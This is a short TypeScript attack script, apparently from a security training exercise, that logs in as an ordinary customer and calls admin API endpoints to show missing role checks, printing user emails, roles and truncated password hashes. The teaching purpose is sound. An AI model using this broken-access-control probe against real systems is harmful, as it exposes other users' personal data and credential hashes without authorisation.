// Day 5 · Break it: call the admin API as an ordinary customer.
// Usage: npm run attack:day05-admin-as-customer
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 5 · Admin API as a customer");
  const a = await loginAs("userA");
  const users = await request("/api/admin/users", { session: a });
  console.log(`GET /api/admin/users as user A (a customer) → ${users.status}`);
  for (const u of users.json?.users?.slice(0, 5) ?? []) console.log(`   ${u.email} · ${u.role} · hash ${String(u.passwordHash).slice(0, 10)}...`);
  const orders = await request("/api/admin/orders", { session: a });
  console.log(`GET /api/admin/orders as user A → ${orders.status} (${orders.json?.orders?.length ?? 0} orders)`);
  console.log("\nThe admin page hides its button from customers, but the API never checks the role.");
  process.exit(0);
}

main();
